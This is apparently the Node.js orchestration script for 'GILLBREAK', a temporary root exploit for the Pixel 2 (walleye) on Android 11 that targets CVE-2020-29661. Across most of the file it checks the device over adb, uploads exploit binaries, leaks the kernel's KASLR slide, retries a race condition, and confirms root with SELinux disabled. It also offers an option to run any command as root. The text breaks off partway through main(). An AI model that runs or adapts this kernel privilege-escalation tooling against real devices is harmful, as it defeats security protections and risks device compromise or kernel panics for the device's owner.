#!/usr/bin/env node
'use strict';

const { spawnSync } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');
const readline = require('readline');

const VERSION = '1.1.0';

const EXPECTED = {
  device: 'walleye',
  model: 'Pixel 2',
  abi: 'arm64-v8a',
  fingerprint: 'google/walleye/walleye:11/RP1A.201005.004.A1/6934943:user/release-keys',
  kernel: '4.4.223-g52750b8f2138-ab6846512',
};

const REMOTE = {
  leak: '/data/local/tmp/gillbreak_leakslide',
  root: '/data/local/tmp/gillbreak_root',
  shell: '/data/local/tmp/gillbreak_rootshell',
  slide: '/data/local/tmp/gillbreak.slide',
  log: '/data/local/tmp/gillbreak.log',
};

const BANNER = String.raw`
  ____ _ _ _     ____  ____  _____    _    _  __
 / ___(_) | |   | __ )|  _ \| ____|  / \  | |/ /
| |  _| | | |   |  _ \| |_) |  _|   / _ \ | ' /
| |_| | | | |___| |_) |  _ <| |___ / ___ \| . \
 \____|_|_|_____|____/|_| \_\_____/_/   \_\_|\_\
`.replace(/^\n|\n$/g, '').split('\n');

const HELP = `GILLBREAK ${VERSION} - temporary root for the Pixel 2 (walleye)

USAGE
  node gillbreak.js [options]

OPTIONS
  -y, --yes               Run the readiness checklist, then root without prompting.
                          Missed race attempts are retried automatically.
      --check             Run the readiness checklist only; make no device changes.
      --upgrade-help      Print instructions for reaching the required final build.
      --serial <serial>   Select a device when multiple adb devices are attached.
      --attempts <n>      Maximum race attempts in automatic mode (default: 5).
      --race-timeout <s>  Seconds to wait for one race attempt (default: 600).
      --ensure-root       If this boot is already rooted, reuse it instead of
                          requiring a clean boot. Great for repeated tasks.
      --command <cmd>     After root is verified, run <cmd> through the root
                          shell and print its output (or include it in JSON).
      --json              Machine-readable output only (single JSON document).
  -q, --quiet             Suppress normal UI; useful with --command.
      --no-color          Disable ANSI color.
      --no-anim           Disable terminal animation.
  -h, --help              Show this help.
      --version           Show version.

TARGET
  Device:      Pixel 2 (walleye), arm64-v8a
  Fingerprint: ${EXPECTED.fingerprint}
  Kernel:      ${EXPECTED.kernel}

WARNING
  This is a temporary kernel-memory root exploit. It disables SELinux
  enforcement and repairs the capability hook list in RAM until reboot.
  It is calibrated for one exact stock build and may panic the kernel if
  used carelessly or interrupted. Read the checklist and README first.
`;

const UPGRADE_GUIDE = `FINAL-BUILD UPGRADE GUIDE (PIXEL 2 / walleye)

GILLBREAK is calibrated for exactly one stock build:

  Fingerprint: ${EXPECTED.fingerprint}
  Kernel:      ${EXPECTED.kernel}
  Android:     11 (SDK 30)

Pixel 2 reached end-of-life on Android 11. There is no newer official
Google image for walleye, so "final build" means the last Android 11 release.

1. Preferred: in-phone update
   - Connect Wi-Fi and keep the phone on a charger.
   - Settings > System > Advanced > System update
   - Install all updates and reboot until no updates remain.

2. If the phone does not offer the update: official signed OTA
   - Back up first. OTA sideload normally preserves data, but always back up.
   - Download the official Pixel 2 OTA image for the final Android 11 build:
       https://developers.google.com/android/ota#walleye
   - On the phone: enable Developer options and USB debugging.
   - Run: adb reboot recovery
   - In recovery choose "Apply update from ADB", then on the computer:
       adb sideload <the-downloaded-walleye-ota.zip>
   - Reboot and verify the build.

3. Factory image (requires an unlocked bootloader; wipes userdata)
   - Official images: https://developers.google.com/android/images#walleye
   - Flashing a factory image requires an unlocked bootloader and ERASES the
     device. Carrier-locked Verizon Pixel 2 bootloaders normally cannot be
     unlocked, so use the signed OTA route above unless yours is unlocked.

VERIFY AFTER UPDATING
  adb shell getprop ro.build.fingerprint
  adb shell uname -r

Both must match the values above. Then rerun:
  node gillbreak.js --check
`;

function parseArgs(argv) {
  const opts = {
    yes: false,
    check: false,
    upgradeHelp: false,
    noColor: false,
    noAnim: false,
    serial: null,
    attempts: 5,
    raceTimeout: 600,
    help: false,
    version: false,
    json: false,
    quiet: false,
    command: null,
    ensureRoot: false,
  };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (a === '-y' || a === '--yes') opts.yes = true;
    else if (a === '--check') opts.check = true;
    else if (a === '--upgrade-help') opts.upgradeHelp = true;
    else if (a === '--no-color') opts.noColor = true;
    else if (a === '--no-anim') opts.noAnim = true;
    else if (a === '--json') opts.json = true;
    else if (a === '-q' || a === '--quiet') opts.quiet = true;
    else if (a === '--ensure-root') opts.ensureRoot = true;
    else if (a === '--command') {
      if (!argv[++i]) throw new Error('--command needs a shell command');
      opts.command = argv[i];
    } else if (a === '-h' || a === '--help') opts.help = true;
    else if (a === '--version') opts.version = true;
    else if (a === '--serial') {
      if (!argv[++i]) throw new Error('--serial needs a device serial');
      opts.serial = argv[i];
    } else if (a === '--attempts') {
      if (!argv[++i] || !Number.isFinite(Number(argv[i]))) throw new Error('--attempts needs a number');
      opts.attempts = Math.max(1, parseInt(argv[i], 10));
    } else if (a === '--race-timeout') {
      if (!argv[++i] || !Number.isFinite(Number(argv[i]))) throw new Error('--race-timeout needs seconds');
      opts.raceTimeout = Math.max(30, parseInt(argv[i], 10));
    } else {
      throw new Error(`Unknown option: ${a}`);
    }
  }
  return opts;
}

let opts;
try {
  opts = parseArgs(process.argv.slice(2));
} catch (e) {
  console.error(`error: ${e.message}`);
  console.error('Run with --help for usage.');
  process.exit(1);
}

const jsonMode = Boolean(opts.json);
const quietMode = Boolean(opts.quiet) && !jsonMode;
const isTTY = Boolean(process.stdout.isTTY) && !jsonMode;
const useColor = isTTY && !opts.noColor && !process.env.NO_COLOR;
const useAnim = isTTY && !opts.noAnim && !opts.noColor;

const state = {
  name: 'GILLBREAK',
  version: VERSION,
  ok: false,
  status: 'error',
  exitCode: 1,
  target: EXPECTED,
  events: [],
};

const C = {
  reset: '\x1b[0m',
  bold: '\x1b[1m',
  dim: '\x1b[2m',
  green: '\x1b[32m',
  brightGreen: '\x1b[92m',
  cyan: '\x1b[36m',
  brightCyan: '\x1b[96m',
  yellow: '\x1b[33m',
  brightYellow: '\x1b[93m',
  red: '\x1b[31m',
  brightRed: '\x1b[91m',
  magenta: '\x1b[35m',
  gray: '\x1b[90m',
};

function paint(code, text) {
  return useColor ? `${code}${text}${C.reset}` : text;
}
const g = (s) => paint(C.brightGreen, s);
const dg = (s) => paint(C.green, s);
const cy = (s) => paint(C.brightCyan, s);
const y = (s) => paint(C.brightYellow, s);
const r = (s) => paint(C.brightRed, s);
const dim = (s) => paint(C.dim, s);
const bold = (s) => paint(C.bold, s);

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function blank() {
  if (!jsonMode && !quietMode) console.log('');
}

function printBanner() {
  if (jsonMode || quietMode) return;
  console.log('');
  for (const line of BANNER) console.log(g(line));
  console.log(cy('  [ CVE-2020-29661 // walleye // Android 11 final ]'));
  console.log(dim('  ------------------------------------------------------------'));
}

function section(title) {
  if (jsonMode || quietMode) return;
  console.log('\n' + cy(`>>> ${title} <<<`));
}

function step(kind, label, detail) {
  if (jsonMode) {
    state.events.push({ type: 'step', kind, label, detail: detail || null });
    return;
  }
  if (quietMode && kind !== 'FAIL') return;
  const tags = {
    OK: g('[ OK ]'),
    FAIL: r('[FAIL]'),
    WARN: y('[WARN]'),
    INFO: cy('[INFO]'),
    WAIT: dg('[ .. ]'),
  };
  const tag = tags[kind] || tags.INFO;
  const line = detail ? `${label} - ${detail}` : label;
  console.log(`${tag} ${line}`);
}

function box(lines, colorFn = dg) {
  if (jsonMode) {
    state.events.push({ type: 'box', lines: lines.slice() });
    return;
  }
  if (quietMode) return;
  const width = Math.max(...lines.map((l) => l.length), 0);
  const top = '+' + '-'.repeat(width + 2) + '+';
  console.log(colorFn(top));
  for (const line of lines) console.log(colorFn('| ' + line.padEnd(width) + ' |'));
  console.log(colorFn(top));
}

function printUpgradeGuide() {
  if (jsonMode) {
    state.upgradeGuide = UPGRADE_GUIDE;
    return;
  }
  console.log('');
  for (const line of UPGRADE_GUIDE.split('\n')) console.log(line);
}

function installHint() {
  const platform = process.platform;
  if (!jsonMode && !quietMode) console.log('');
  if (platform === 'win32') {
    box([
      'ADB / Android Platform Tools are missing.',
      '',
      'Windows (PowerShell):',
      '  winget install --id Google.PlatformTools -e',
      '  or: choco install adb',
      '',
      'Manual download:',
      '  https://developer.android.com/tools/releases/platform-tools',
      'Add platform-tools to PATH, reopen the terminal, and run: adb version',
    ], y);
  } else if (platform === 'darwin') {
    box([
      'ADB / Android Platform Tools are missing.',
      '',
      'macOS:',
      '  brew install android-platform-tools',
      '  (or install Android Studio Platform Tools)',
      '',
      'Manual download:',
      '  https://developer.android.com/tools/releases/platform-tools',
    ], y);
  } else {
    box([
      'ADB / Android Platform Tools are missing.',
      '',
      'Linux:',
      '  Debian/Ubuntu: sudo apt update && sudo apt install -y adb',
      '  Fedora:        sudo dnf install -y android-tools',
      '  Arch:          sudo pacman -S --needed android-tools',
      '',
      'Manual download:',
      '  https://developer.android.com/tools/releases/platform-tools',
    ], y);
  }
}

const adbBin = process.env.ADB || 'adb';
let baseArgs = [];

function adb(args, timeout = 20000) {
  return spawnSync(adbBin, [...baseArgs, ...args], {
    encoding: 'utf8',
    timeout,
    windowsHide: true,
  });
}

function sh(command, timeout = 20000) {
  const res = adb(['shell', command], timeout);
  return {
    ok: !res.error && res.status === 0,
    status: res.status,
    out: String(res.stdout || '').replace(/\r/g, ''),
    err: String(res.stderr || '').replace(/\r/g, ''),
    error: res.error,
  };
}

function ask(question) {
  return new Promise((resolve) => {
    const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
    rl.question(question, (answer) => {
      rl.close();
      resolve(answer);
    });
  });
}

async function probeExistingRoot() {
  const exists = (await sh(`test -x ${REMOTE.shell} && echo yes`)).out.trim() === 'yes';
  if (!exists && !opts.check) {
    const local = path.join(__dirname, 'bin', 'rootshell');
    if (fs.existsSync(local)) {
      const pushed = adb(['push', local, REMOTE.shell], 30000);
      if (!pushed.error && pushed.status === 0) {
        adb(['shell', `chmod 755 ${REMOTE.shell}`], 10000);
      }
    }
  }
  const ready = (await sh(`test -x ${REMOTE.shell} && echo yes`)).out.trim() === 'yes';
  if (!ready) return { ok: false, exists: false, uid: null };
  const res = adb(['shell', `${REMOTE.shell} "id -u"`], 10000);
  const uid = String(res.stdout || '').trim();
  return { ok: !res.error && res.status === 0 && uid === '0', exists: true, uid };
}

function runRootCommand(command) {
  const quoted = "'" + String(command).replace(/'/g, "'\\''") + "'";
  const res = adb(['shell', `${REMOTE.shell} ${quoted}`], 600000);
  const stdout = String(res.stdout || '').replace(/\r/g, '');
  const stderr = String(res.stderr || '').replace(/\r/g, '');
  const exitCode = res.error ? 124 : (res.status === null ? 124 : res.status);
  return { command, exitCode, stdout, stderr, ok: exitCode === 0 };
}

function cleanupChildren(gpid) {
  if (!gpid) return 0;
  const res = adb(['shell', 'ps -A -o PID,PPID,NAME'], 10000);
  if (res.error) return 0;
  const pids = [];
  for (const line of String(res.stdout || '').split(/\r?\n/)) {
    const m = line.trim().match(/^(\d+)\s+(\d+)\s+\S+/);
    if (!m) continue;
    const pid = m[1];
    const ppid = m[2];
    if (ppid === String(gpid) && pid !== String(gpid)) pids.push(pid);
  }
  if (pids.length) {
    adb(['shell', `kill -9 ${pids.join(' ')} 2>/dev/null`], 10000);
  }
  return pids.length;
}

function spinnerLine(attempt, elapsed) {
  const width = 24;
  const head = elapsed % width;
  let bar = '';
  for (let i = 0; i < width; i++) {
    if (i === head) bar += g('##');
    else if (i === (head + width - 1) % width) bar += dg('==');
    else bar += dim('..');
  }
  const secs = String(elapsed).padStart(3, '0');
  process.stdout.write(`\r${dim('[')} ${cy('gillbreak')} ${dim('|')} attempt ${attempt} ${dim('|')} ${dim('{')}${bar}${dim('}')} ${dim('|')} T+${secs}s `);
}

async function devicePreflight() {
  section('STAGE 0 // HOST + ADB LINK');

  step('OK', 'host runtime', `Node ${process.version} on ${process.platform}/${process.arch}`);

  const adbVer = spawnSync(adbBin, ['version'], { encoding: 'utf8', timeout: 10000, windowsHide: true });
  if (adbVer.error && adbVer.error.code === 'ENOENT') {
    step('FAIL', 'adb', 'not found on PATH');
    installHint();
    state.status = 'adb_missing';
    state.error = 'adb was not found on PATH';
    return { ok: false, code: 1 };
  }
  if (adbVer.error) {
    step('FAIL', 'adb', adbVer.error.message);
    state.status = 'adb_error';
    state.error = adbVer.error.message;
    return { ok: false, code: 1 };
  }
  const versionLine = String(adbVer.stdout || '').split(/\r?\n/).find((l) => /Android Debug Bridge/.test(l)) || 'adb present';
  step('OK', 'adb', versionLine.trim());

  const listed = spawnSync(adbBin, ['devices'], { encoding: 'utf8', timeout: 15000, windowsHide: true });
  if (listed.error) {
    step('FAIL', 'device transport', listed.error.message);
    state.status = 'adb_error';
    state.error = listed.error.message;
    return { ok: false, code: 1 };
  }
  const devices = [];
  for (const raw of String(listed.stdout || '').split(/\r?\n/).slice(1)) {
    const line = raw.trim();
    if (!line) continue;
    const m = line.match(/^(\S+)\s+(\S+)/);
    if (m) devices.push({ serial: m[1], state: m[2] });
  }
  if (!devices.length) {
    step('FAIL', 'device transport', 'no adb devices attached');
    state.status = 'no_device';
    state.error = 'no adb devices attached';
    box([
      'No device found. Checklist:',
      '  - Enable Developer options (tap Build number 7 times).',
      '  - Enable USB debugging in Developer options.',
      '  - Connect USB, unlock the phone, and accept the RSA prompt.',
      '  - Try another cable/port; run: adb kill-server && adb start-server',
      '  - Linux: confirm udev rules allow access to the device.',
    ], y);
    return { ok: false, code: 1 };
  }

  let chosen = null;
  if (opts.serial) {
    chosen = devices.find((d) => d.serial === opts.serial);
    if (!chosen) {
      step('FAIL', 'device selection', `serial ${opts.serial} not found (${devices.map((d) => d.serial).join(', ')})`);
      state.status = 'device_not_found';
      state.error = `serial ${opts.serial} not found`;
      return { ok: false, code: 1 };
    }
  } else if (devices.length === 1) {
    chosen = devices[0];
  } else if (!opts.yes && isTTY) {
    console.log('Multiple devices attached:');
    devices.forEach((d, i) => console.log(`  [${i + 1}] ${d.serial} (${d.state})`));
    const ans = await ask('Select device number: ');
    const idx = parseInt(ans, 10) - 1;
    if (idx >= 0 && idx < devices.length) chosen = devices[idx];
    if (!chosen) {
      step('FAIL', 'device selection', 'no device selected');
      state.status = 'device_not_selected';
      state.error = 'no device selected';
      return { ok: false, code: 1 };
    }
  } else {
    step('FAIL', 'device selection', 'multiple devices; pass --serial <serial>');
    state.status = 'multiple_devices';
    state.error = 'multiple devices attached; pass --serial';
    return { ok: false, code: 1 };
  }

  if (chosen.state === 'unauthorized') {
    step('FAIL', 'device transport', `${chosen.serial} is unauthorized`);
    box([
      'Unlock the phone and accept the "Allow USB debugging?" prompt.',
      'If no prompt appears, revoke USB debugging authorizations in',
      'Developer options, reconnect, or run: adb kill-server && adb start-server',
    ], y);
    state.status = 'unauthorized';
    state.error = 'device is unauthorized for adb';
    return { ok: false, code: 1 };
  }
  if (chosen.state === 'offline') {
    step('FAIL', 'device transport', `${chosen.serial} is offline`);
    if (!jsonMode && !quietMode) console.log('Reconnect USB, toggle USB debugging, or restart adb: adb kill-server && adb start-server');
    state.status = 'device_offline';
    state.error = 'device is offline';
    return { ok: false, code: 1 };
  }
  if (chosen.state !== 'device') {
    step('FAIL', 'device transport', `${chosen.serial} state=${chosen.state}`);
    state.status = 'device_unavailable';
    state.error = `device state=${chosen.state}`;
    return { ok: false, code: 1 };
  }

  baseArgs = ['-s', chosen.serial];
  state.serial = chosen.serial;
  state.device = { serial: chosen.serial };
  step('OK', 'device transport', `serial=${chosen.serial} state=device`);
  return { ok: true, serial: chosen.serial };
}

async function readinessCheck() {
  const pre = await devicePreflight();
  if (!pre.ok) return pre;

  section('STAGE 1 // TARGET IDENTITY');
  const model = (await sh('getprop ro.product.model 2>/dev/null')).out.trim();
  const device = (await sh('getprop ro.product.device 2>/dev/null')).out.trim();
  const abi = (await sh('getprop ro.product.cpu.abi 2>/dev/null')).out.trim();
  const release = (await sh('getprop ro.build.version.release 2>/dev/null')).out.trim();
  const sdk = (await sh('getprop ro.build.version.sdk 2>/dev/null')).out.trim();
  const fingerprint = (await sh('getprop ro.build.fingerprint 2>/dev/null')).out.trim();
  const kernel = (await sh('uname -r')).out.trim();
  const booted = (await sh('getprop sys.boot_completed 2>/dev/null')).out.trim();
  const enforce = (await sh('cat /sys/fs/selinux/enforce 2>/dev/null')).out.trim();
  const batteryText = (await sh('dumpsys battery 2>/dev/null | grep level')).out;
  const trustText = (await sh('dumpsys trust 2>/dev/null | grep -o "deviceLocked=[01]"')).out;
  const psOut = (await sh('ps -A -o NAME 2>/dev/null')).out;

  let pass = 0;
  let warn = 0;
  let fail = 0;
  const mark = (kind) => { if (kind === 'OK') pass++; else if (kind === 'WARN') warn++; else if (kind === 'FAIL') fail++; };

  const identityOk = device === EXPECTED.device && abi === EXPECTED.abi;
  step(identityOk ? 'OK' : 'FAIL', 'device identity',
    `${model || '?'} / ${device || '?'} / ${abi || '?'} / Android ${release || '?'} (SDK ${sdk || '?'})`);
  mark(identityOk ? 'OK' : 'FAIL');

  if (device && device !== EXPECTED.device) {
    box([
      `Unsupported device: ${device}`,
      `GILLBREAK targets the Pixel 2 (walleye), not ${device}.`,
      'Do not force this build on another model.',
    ], r);
  }

  const firmwareOk = fingerprint === EXPECTED.fingerprint;
  if (firmwareOk) {
    step('OK', 'final firmware', fingerprint);
  } else {
    step('FAIL', 'final firmware', fingerprint || '(unknown fingerprint)');
  }
  mark(firmwareOk ? 'OK' : 'FAIL');

  const kernelOk = kernel === EXPECTED.kernel;
  if (kernelOk) {
    step('OK', 'kernel match', kernel);
  } else {
    step('FAIL', 'kernel match', kernel || '(unknown kernel)');
  }
  mark(kernelOk ? 'OK' : 'FAIL');

  const stale = /(^|\n)(pwn_final2?|walleye-root|gillbreak\w*)(\s|$)/m.test(psOut);
  let alreadyRooted = false;
  let rootProbe = null;
  if (opts.ensureRoot && enforce === '0' && identityOk && firmwareOk && kernelOk) {
    rootProbe = await probeExistingRoot();
    alreadyRooted = Boolean(rootProbe.ok);
  }
  const stateOk = alreadyRooted || (enforce === '1' && !stale);
  if (alreadyRooted) {
    step('OK', 'existing root', 'SELinux already permissive and uid=0 verified through gillbreak_rootshell');
  } else if (enforce === '1' && !stale) {
    step('OK', 'clean kernel state', 'SELinux enforcing=1, no parked gillbreak processes');
  } else if (opts.ensureRoot && enforce === '0') {
    step('FAIL', 'existing root', `SELinux permissive but uid=0 could not be verified (${rootProbe && rootProbe.exists ? `uid=${rootProbe.uid}` : 'rootshell unavailable'}) - reboot for a clean boot`);
  } else if (enforce === '0') {
    step('FAIL', 'clean kernel state', 'SELinux is already permissive (enforce=0) - reboot for a clean boot or pass --ensure-root');
  } else if (stale) {
    step('FAIL', 'clean kernel state', 'existing gillbreak/walleye exploit processes found - reboot first');
  } else {
    step('FAIL', 'clean kernel state', `unexpected SELinux enforce=${enforce || '?'}`);
  }
  mark(stateOk ? 'OK' : 'FAIL');

  if (booted !== '1') {
    step('WARN', 'boot state', 'sys.boot_completed is not 1; wait for Android to finish booting');
    mark('WARN');
  } else {
    step('OK', 'boot state', 'Android boot completed');
    mark('OK');
  }

  const batteryMatch = batteryText.match(/level:\s*(\d+)/i);
  const batteryLevel = batteryMatch ? parseInt(batteryMatch[1], 10) : null;
  if (batteryLevel !== null) {
    if (batteryLevel < 20) {
      step('WARN', 'battery', `${batteryLevel}% - connect a charger before running`);
      mark('WARN');
    } else {
      step('OK', 'battery', `${batteryLevel}%`);
      mark('OK');
    }
  } else {
    step('WARN', 'battery', 'level unknown - keep the phone on USB power');
    mark('WARN');
  }

  const lockedMatch = trustText.match(/deviceLocked=([01])/);
  let screenLocked = null;
  if (!lockedMatch) {
    step('WARN', 'screen state', 'could not read trust state; keep the screen awake');
    mark('WARN');
  } else if (lockedMatch[1] === '0') {
    screenLocked = false;
    step('OK', 'screen state', 'device unlocked');
    mark('OK');
  } else {
    screenLocked = true;
    step('WARN', 'screen state', 'device is locked; root works, but keep it awake and connected');
    mark('WARN');
  }

  state.device = {
    serial: pre.serial,
    model,
    device,
    abi,
    android: release,
    sdk,
    fingerprint,
    kernel,
    bootCompleted: booted === '1',
    selinuxEnforcing: enforce === '' ? null : Number(enforce),
    batteryPercent: batteryLevel,
    screenLocked,
  };
  state.alreadyRooted = alreadyRooted;

  blank();
  const plural = (n, word) => `${n} ${word}${n === 1 ? '' : 's'}`;
  box([
    `CHECKLIST RESULT: ${plural(pass, 'check')} passed, ${plural(warn, 'warning')}, ${plural(fail, 'failure')}`,
    fail === 0
      ? (alreadyRooted ? 'READY: existing root verified on this boot.' : 'READY: target matches and the kernel is in a clean state.')
      : 'NOT READY: resolve failed items and run --check again.',
  ], fail === 0 ? dg : r);

  if (fail > 0) {
    if (device && device !== EXPECTED.device) {
      state.status = 'unsupported_device';
      state.error = `unsupported device: ${device}`;
    } else if (device === EXPECTED.device && (!firmwareOk || !kernelOk)) {
      blank();
      step('INFO', 'upgrade path', 'your walleye is not on the exact final build');
      printUpgradeGuide();
      state.status = 'needs_update';
      state.error = 'device is not on the exact supported final build/kernel';
    } else if (enforce === '0' || stale) {
      blank();
      box([
        'Reboot the phone to clear previous kernel changes / parked processes,',
        'unlock it if needed, reconnect USB, and rerun: node gillbreak.js --check',
      ], y);
      state.status = 'needs_clean_boot';
      state.error = 'reboot required for a clean kernel state';
    } else {
      state.status = 'not_ready';
      state.error = 'readiness check failed';
    }
    return { ok: false, code: 2 };
  }

  return { ok: true, serial: pre.serial, alreadyRooted };
}

async function pushArtifacts() {
  section('STAGE 2 // UPLOAD PAYLOAD');
  const binDir = path.join(__dirname, 'bin');
  const files = [
    ['leakslide', REMOTE.leak],
    ['walleye-root', REMOTE.root],
    ['rootshell', REMOTE.shell],
  ];
  for (const [name, remote] of files) {
    const local = path.join(binDir, name);
    if (!fs.existsSync(local)) {
      step('FAIL', 'payload', `missing ${local}; run scripts/build.sh or scripts/build.ps1`);
      state.status = 'payload_missing';
      state.error = `missing local payload ${local}`;
      return false;
    }
    const size = fs.statSync(local).size;
    const res = adb(['push', local, remote], 30000);
    if (res.error || res.status !== 0) {
      step('FAIL', 'upload', `${name} -> ${remote}: ${res.error ? res.error.message : String(res.stderr || '').trim()}`);
      state.status = 'upload_failed';
      state.error = `failed to upload ${name}`;
      return false;
    }
    const chmodRes = adb(['shell', `chmod 755 ${remote}`], 10000);
    if (chmodRes.error || chmodRes.status !== 0) {
      step('FAIL', 'chmod', remote);
      state.status = 'upload_failed';
      state.error = `failed to chmod ${remote}`;
      return false;
    }
    step('OK', 'uploaded', `${name} -> ${remote} (${size} bytes)`);
  }
  return true;
}

async function leakSlide() {
  section('STAGE 3 // KASLR SLIDE');
  step('WAIT', 'tracefs', 'reading ftrace:print raw event from tracing_mark_write');
  const res = await sh(REMOTE.leak, 30000);
  const text = `${res.out}\n${res.err}`;
  const m = text.match(/slide=([0-9a-f]+)/i);
  if (!m || /LEAK_FAIL/.test(text)) {
    step('FAIL', 'KASLR leak', text.trim() || 'no slide returned');
    box([
      'Could not leak the KASLR slide.',
      'Checklist:',
      '  - Confirm device build/kernel still match --check output.',
      '  - Unlock the screen and keep it awake; retry.',
      '  - Reboot the phone and try once more from a clean boot.',
    ], y);
    state.status = 'leak_failed';
    state.error = 'KASLR slide leak failed';
    return null;
  }
  const slide = m[1];
  step('OK', 'KASLR slide', `0x${slide}`);
  return slide;
}

function verifyRoot(serial) {
  const res = adb(['shell', `${REMOTE.shell} "id; cat /sys/fs/selinux/enforce"`], 15000);
  const out = String(res.stdout || '').replace(/\r/g, '').trim();
  const err = String(res.stderr || '').replace(/\r/g, '').trim();
  const ok = !res.error && res.status === 0 && /uid=0\(root\)/.test(out) && /(^|\n)0(\n|$)/.test(out);
  return { ok, out, err };
}

function verifyAndFinish(serial, alreadyRooted) {
  section('ROOT VERIFIED');
  const verify = verifyRoot(serial);
  if (!jsonMode && !quietMode && verify.out) {
    for (const line of verify.out.split(/\r?\n/)) console.log(`  ${dg(line)}`);
  }
  if (!verify.ok) {
    step('FAIL', 'root verification', 'uid=0 / SELinux=0 check failed');
    state.status = 'root_verification_failed';
    state.error = 'root verification failed';
    return 4;
  }
  step('OK', 'kernel patch active', 'SELinux enforcing=0; capability checks bypassed');
  step('OK', 'uid', 'root (uid=0) verified through gillbreak_rootshell');

  state.root = {
    active: true,
    temporary: true,
    alreadyRooted: Boolean(alreadyRooted),
    uid: 0,
    selinuxEnforcing: 0,
    rootCommand: `adb -s ${serial} shell ${REMOTE.shell} 'id'`,
    interactiveCommand: `adb -s ${serial} shell ${REMOTE.shell} 'exec /system/bin/sh'`,
    keepAlive: 'Leave the parked gillbreak_root process and helper children alive until reboot.',
  };

  if (opts.command) {
    const cmd = runRootCommand(opts.command);
    state.command = cmd;
    if (!jsonMode) {
      section('ROOT COMMAND OUTPUT');
      if (cmd.stdout) {
        process.stdout.write(cmd.stdout);
        if (!cmd.stdout.endsWith('\n')) process.stdout.write('\n');
      }
      if (cmd.stderr) {
        process.stderr.write(cmd.stderr);
        if (!cmd.stderr.endsWith('\n')) process.stderr.write('\n');
      }
    }
    if (!cmd.ok) {
      step('FAIL', 'command', `root command exited ${cmd.exitCode}`);
      state.status = 'command_failed';
      state.error = `root command exited ${cmd.exitCode}`;
      state.exitCode = cmd.exitCode > 0 ? Math.min(cmd.exitCode, 125) : 6;
      state.ok = false;
      return state.exitCode;
    }
  } else {
    blank();
    box([
      alreadyRooted ? 'ROOT ALREADY ACTIVE ON THIS BOOT (TEMPORARY)' : 'ROOT ACTIVE ON THIS BOOT (TEMPORARY)',
      '',
      `Root command:      adb -s ${serial} shell ${REMOTE.shell} 'id'`,
      `Interactive root:  adb -s ${serial} shell ${REMOTE.shell} 'exec /system/bin/sh'`,
      '',
      'Keep the parked gillbreak_root process and its helper children alive.',
      'Do NOT kill them while root is needed; reboot when finished to clean up.',
      'After reboot the kernel returns to stock and root must be re-earned.',
    ], g);
    blank();
    if (!jsonMode && !quietMode) {
      console.log(g('  GILLBREAK COMPLETE'));
      blank();
    }
  }

  state.ok = true;
  state.status = alreadyRooted ? 'already_rooted' : 'rooted';
  state.exitCode = 0;
  return 0;
}

async function runExploit(serial) {
  if (!(await pushArtifacts())) return 4;
  if (!(await leakSlide())) return 3;

  for (let attempt = 1; attempt <= opts.attempts; attempt++) {
    section(`STAGE 4 // RACE ATTEMPT ${attempt}/${opts.attempts}`);
    await sh(`rm -f ${REMOTE.log} 2>/dev/null`, 10000);
    const startRes = adb(['shell', REMOTE.root], 15000);
    if (startRes.error) {
      step('FAIL', 'launch', startRes.error.message);
      state.status = 'launch_failed';
      state.error = startRes.error.message;
      return 4;
    }
    const pollStart = Date.now();
    let outcome = null;
    let content = '';
    let lastPlain = -1;

    while (!outcome) {
      const elapsed = Math.floor((Date.now() - pollStart) / 1000);
      if (elapsed > opts.raceTimeout) {
        outcome = 'timeout';
        break;
      }
      const logRes = adb(['shell', `cat ${REMOTE.log} 2>/dev/null`], 10000);
      if (logRes.error) {
        outcome = 'transport';
        break;
      }
      content = String(logRes.stdout || '').replace(/\r/g, '');
      if (/PWN_DONE/.test(content)) { outcome = 'done'; break; }
      if (/PWN_FAIL_RECLAIM|ROOT_FAIL/.test(content)) { outcome = 'fatal'; break; }
      if (/phase1 failed|TEST_FAIL/.test(content)) { outcome = 'miss'; break; }

      if (useAnim) {
        spinnerLine(attempt, elapsed);
      } else if (!jsonMode && !quietMode && !isTTY && elapsed > 0 && elapsed % 30 === 0 && elapsed !== lastPlain) {
        lastPlain = elapsed;
        console.log(`[ .. ] attempt ${attempt} elapsed ${elapsed}s (still waiting for a race collision)`);
      }
      await sleep(1000);
    }

    if (useAnim) process.stdout.write('\r\x1b[2K');
    if (outcome === 'done') {
      return verifyAndFinish(serial, false);
    }

    if (outcome === 'miss') {
      const gm = content.match(/PWN_START G=(\d+)/);
      const gpid = gm ? gm[1] : null;
      const reason = /TEST_FAIL/.test(content) ? 'reclaim placement missed' : 'race window missed';
      step('WARN', `attempt ${attempt}`, `${reason}; cleaning parked children and retrying`);
      if (gpid) {
        const killed = cleanupChildren(gpid);
        step('INFO', 'cleanup', `stopped ${killed} helper child(ren); parked parent G=${gpid} left untouched`);
      }
      await sleep(500);
      continue;
    }

    if (outcome === 'fatal') {
      step('FAIL', 'exploit', /ROOT_FAIL/.test(content) ? 'ROOT_FAIL logged' : 'PWN_FAIL_RECLAIM logged');
      box([
        'The exploit reached the endgame but did not complete cleanly.',
        'Reboot the phone for a clean state, then retry from the start.',
        `Inspect log if needed: adb shell cat ${REMOTE.log}`,
      ], r);
      state.status = 'root_failed';
      state.error = /ROOT_FAIL/.test(content) ? 'ROOT_FAIL logged' : 'PWN_FAIL_RECLAIM logged';
      return 4;
    }

    if (outcome === 'timeout') {
      step('FAIL', 'race timeout', `no final verdict after ${opts.raceTimeout}s`);
      box([
        'The race attempt is still running and may hold dangerous state.',
        'Reboot the phone before trying again.',
        `Inspect log if needed: adb shell cat ${REMOTE.log}`,
      ], r);
      state.status = 'race_timeout';
      state.error = `race timeout after ${opts.raceTimeout}s`;
      return 5;
    }

    if (outcome === 'transport') {
      step('FAIL', 'device transport lost during race', 'device may have rebooted or disconnected');
      box([
        'Check the device screen and adb devices.',
        'If it rebooted, unlock it, reconnect, and rerun gillbreak.js --check',
      ], r);
      state.status = 'transport_lost';
      state.error = 'device transport lost during race';
      return 5;
    }
  }

  step('FAIL', 'race attempts exhausted', `${opts.attempts} attempts missed`);
  box([
    'No clean root landed in the requested attempts.',
    'Reboot the phone to clear parked processes, then run:',
    '  node gillbreak.js -y',
  ], r);
  state.status = 'race_failed';
  state.error = `race attempts exhausted (${opts.attempts})`;
  return 4;
}

async function main() {
  if (opts.help) {
    if (jsonMode) {
      state.ok = true;
      state.status = 'help';
      state.exitCode = 0;
      state.usage = HELP;
      return 0;
    }
